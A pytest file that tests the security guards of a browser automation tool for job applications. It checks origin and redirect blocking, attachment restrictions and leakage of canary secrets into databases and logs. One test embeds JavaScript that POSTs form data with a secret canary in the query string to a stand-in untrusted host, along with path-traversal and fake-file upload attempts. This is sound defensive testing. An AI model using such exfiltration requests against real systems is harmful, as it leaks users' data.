"""Security & sensitive canary audit tests (S01, S02, Req #3 multipart, Req #4 WAL/temp/logs)."""

from __future__ import annotations

import logging
from pathlib import Path

import pytest

from backend.app.browser.observer import PageObserver
from backend.app.browser.session import BrowserSession
from backend.app.browser.submitter import IsolatedSubmitter
from backend.app.browser.tools import BrowserTools
from backend.app.config import AppConfig
from backend.app.domain.exceptions import PolicyDeniedError
from backend.app.domain.models import (
    ClickArgs,
    FillArgs,
    NavigateArgs,
    SafeClickIntent,
    UploadArgs,
)
from backend.app.domain.state_machine import TaskState
from backend.app.persistence.db import SQLiteDatabase
from backend.app.persistence.migrator import run_migrations
from backend.app.persistence.repositories import TaskStore
from backend.app.policy.gateway import PolicyGateway
from backend.app.tasks.executor import DeterministicTaskExecutor
from backend.app.tasks.review import ReviewManager
from backend.app.tasks.submission import SubmissionController
from eval.fixtures.synthetic_data import (
    SYNTHETIC_PDF_BYTES,
    build_synthetic_resolver,
)
from eval.mock_ats.server import MockATSServer
from eval.oracles.sprint01_oracle import Sprint01Oracle


def test_s01_multipart_upload_preserves_origin_redirect_and_attachment_restrictions(
    mock_ats_server: MockATSServer, tmp_path: Path
) -> None:
    """Req #3 & S01: Verify multipart/form-data handling does NOT weaken URL, redirect, or attachment guards."""
    cfg = AppConfig(
        app_data_dir=tmp_path / "app-data",
        headless=True,
        browser_timeout_ms=6_000,
        navigation_timeout_ms=6_000,
        bypass_proxy_for_loopback=True,
    )
    resolver, redaction = build_synthetic_resolver(
        base_url=mock_ats_server.base_url,
        files_dir=tmp_path / "files",
    )
    # Also register an out-of-root traversal attachment & fake PDF to test upload gate
    outside_pdf = tmp_path / "outside_resume.pdf"
    outside_pdf.write_bytes(SYNTHETIC_PDF_BYTES)
    resolver.register_attachment(
        "fixture:attachment:outside_traversal",
        outside_pdf,
        display_name="outside_resume.pdf",
        mime="application/pdf",
        allowed=True,
    )
    fake_pdf = (tmp_path / "files") / "fake.pdf"
    fake_pdf.write_bytes(b"NOT_A_PDF_PAYLOAD")
    resolver.register_attachment(
        "fixture:attachment:fake_pdf",
        fake_pdf,
        display_name="fake.pdf",
        mime="application/pdf",
        allowed=True,
    )

    policy = PolicyGateway(
        allowed_origins={mock_ats_server.base_url},
        resolver=resolver,
        config=cfg,
        allow_explicit_loopback=True,
    )
    oracle = Sprint01Oracle(store=mock_ats_server.store, redaction=redaction)

    with BrowserSession(policy=policy, config=cfg) as session:
        observer = PageObserver(session=session, redaction=redaction)
        tools = BrowserTools(
            session=session, observer=observer, policy=policy, resolver=resolver, redaction=redaction
        )

        # 1. Direct cross-origin POST multipart/form-data is BLOCKED before leaving browser
        assert tools.navigate(NavigateArgs(approved_url_ref="url:standard")).status == "ok"
        session.clear_blocked_urls()
        cross_post_ok = session.page.evaluate(
            """async () => {
                const fd = new FormData();
                fd.append('resume_file', new Blob(['%PDF-1.4'], {type: 'application/pdf'}), 'a.pdf');
                try {
                    await fetch('https://untrusted.example.invalid/upload?secret=CANARY-ID-9988776655', {
                        method: 'POST', body: fd
                    });
                    return true;
                } catch (e) {
                    return false;
                }
            }"""
        )
        assert cross_post_ok is False
        assert any("untrusted.example.invalid" in u for u in session.blocked_urls)
        assert all("CANARY" not in u and "?" not in u for u in session.blocked_urls)

        # 2. Authorized POST multipart/form-data returning 303 redirect to untrusted origin is DETECTED
        session.clear_blocked_urls()
        session.page.evaluate(
            """async () => {
                const fd = new FormData();
                fd.append('resume_file', new Blob(['%PDF-1.4'], {type: 'application/pdf'}), 'a.pdf');
                try {
                    await fetch('/redirect/multipart_external', { method: 'POST', body: fd });
                } catch (e) {}
            }"""
        )
        # Poll for the browser response event instead of a fixed sleep (flaky on busy CI hosts).
        for _ in range(40):
            if any("untrusted.example.invalid" in u for u in session.blocked_urls):
                break
            session.page.wait_for_timeout(50)
        assert any("untrusted.example.invalid" in u for u in session.blocked_urls)

        # 3. Attachment authorization still blocks unauthorized decoy, path traversal, and fake PDF
        obs = tools.observe()
        file_el = next(e for e in obs.elements if e.name_attr == "resume_file")
        for bad_ref in (
            "fixture:attachment:unauthorized_decoy",
            "fixture:attachment:outside_traversal",
            "fixture:attachment:fake_pdf",
            "fixture:attachment:does_not_exist",
        ):
            res = tools.upload(
                UploadArgs(
                    observation_id=obs.observation_id,
                    element_id=file_el.element_id,
                    attachment_ref=bad_ref,
                )
            )
            assert res.status == "denied"
            assert res.code in ("POLICY_DENIED", "UNSUPPORTED_FILE")

        # 4. Disguised submit & cross-origin navigation remain blocked
        assert tools.navigate(NavigateArgs(approved_url_ref="url:security_trap")).status == "ok"
        obs_trap = tools.observe()
        for label in ("下一步", "继续", "保存并继续"):
            el = next(e for e in obs_trap.elements if label in e.label)
            res = tools.click(
                ClickArgs(
                    observation_id=obs_trap.observation_id,
                    element_id=el.element_id,
                    intent=SafeClickIntent.NEXT_STEP,
                )
            )
            assert res.status == "denied" and res.code == "POLICY_DENIED"

    assert oracle.verify_zero_side_effects(case_id="S01-MULTIPART-AND-BOUNDARIES").passed is True


def test_s02_zero_canary_leakage_across_sqlite_wal_backups_logs_and_tool_results(
    mock_ats_server: MockATSServer,
    tmp_path: Path,
    caplog: pytest.LogCaptureFixture,
) -> None:
    """Req #4 & S02: Scan SQLite main DB, active WAL/SHM, backup files, logs, errors, and tool outputs."""
    caplog.set_level(logging.DEBUG)
    cfg = AppConfig(
        app_data_dir=tmp_path / "app-data",
        headless=True,
        browser_timeout_ms=6_000,
        navigation_timeout_ms=6_000,
        bypass_proxy_for_loopback=True,
    )
    db = SQLiteDatabase(cfg.db_path)
    run_migrations(db)

    resolver, redaction = build_synthetic_resolver(
        base_url=mock_ats_server.base_url,
        files_dir=tmp_path / "files",
    )
    policy = PolicyGateway(
        allowed_origins={mock_ats_server.base_url},
        resolver=resolver,
        config=cfg,
        allow_explicit_loopback=True,
    )
    store = TaskStore(db, redaction=redaction)
    collected_outputs: list[str] = []

    task = store.create_task(
        job_ref="job:s02-canary",
        profile_fixture_ref="fixture:default",
        apply_url_ref="url:standard",
        allowed_origin=mock_ats_server.base_url,
        form_type="standard",
        application_key="std-default",
    )

    with BrowserSession(policy=policy, config=cfg) as session:
        observer = PageObserver(session=session, redaction=redaction)
        tools = BrowserTools(
            session=session, observer=observer, policy=policy, resolver=resolver, redaction=redaction
        )
        review_mgr = ReviewManager(store=store, session=session, resolver=resolver, redaction=redaction)
        executor = DeterministicTaskExecutor(
            store=store, tools=tools, resolver=resolver, review_manager=review_mgr, config=cfg
        )
        submitter = IsolatedSubmitter(session=session, observer=observer, policy=policy)
        sub_ctrl = SubmissionController(
            store=store, observer=observer, review_manager=review_mgr, submitter=submitter
        )

        # Force an error while attempting to fill a secret canary (disabled input -> PolicyDenied)
        assert tools.navigate(NavigateArgs(approved_url_ref="url:standard")).status == "ok"
        session.page.evaluate("() => { document.getElementById('id_number').disabled = true; }")
        obs_err = tools.observe()
        collected_outputs.append(obs_err.model_dump_json())
        id_el = next(e for e in obs_err.elements if e.name_attr == "id_number")
        err_res = tools.fill(
            FillArgs(
                observation_id=obs_err.observation_id,
                element_id=id_el.element_id,
                value_ref="fixture:secret:id_number",
            )
        )
        collected_outputs.append(err_res.model_dump_json())
        assert err_res.status == "denied"

        # Now run full end-to-end submission with active canaries
        outcome = executor.run_until_review_or_wait(task.id)
        assert outcome.task.state == TaskState.REVIEW and outcome.review_snapshot is not None
        snap = outcome.review_snapshot
        collected_outputs.append(str(snap.manifest))

        review_mgr.approve_snapshot(
            task_id=task.id,
            review_id=snap.id,
            expected_digest=snap.digest,
            expected_task_revision=outcome.task.revision,
        )
        done = sub_ctrl.submit_approved_task(
            task_id=task.id,
            review_id=snap.id,
            attachment_refs=list(outcome.used_attachment_refs),
        )
        assert done.state == TaskState.SUCCEEDED

        # Create a backup file to verify backup hygiene as well
        backup_file = cfg.app_data_dir / "business.backup.sqlite"
        db.backup_to(backup_file)

    # Scan ALL files in app_data_dir (main sqlite, -wal, -shm, backup, any temp files)
    scanned_files = list(cfg.app_data_dir.rglob("*"))
    assert any(p.name == "business.sqlite" for p in scanned_files)
    for fpath in scanned_files:
        if fpath.is_file():
            raw_text = fpath.read_bytes().decode("utf-8", errors="ignore")
            leaks = redaction.find_leaks(raw_text)
            assert leaks == [], f"Canary leaked in file {fpath.name}: {leaks}"

    # Scan captured logging output + all collected observations/tool results/manifests
    collected_outputs.append(caplog.text)
    for j in store.list_journal(task.id):
        collected_outputs.append(str(j.evidence))
    for text in collected_outputs:
        leaks = redaction.find_leaks(text)
        assert leaks == [], f"Canary leaked in runtime output: {leaks}"
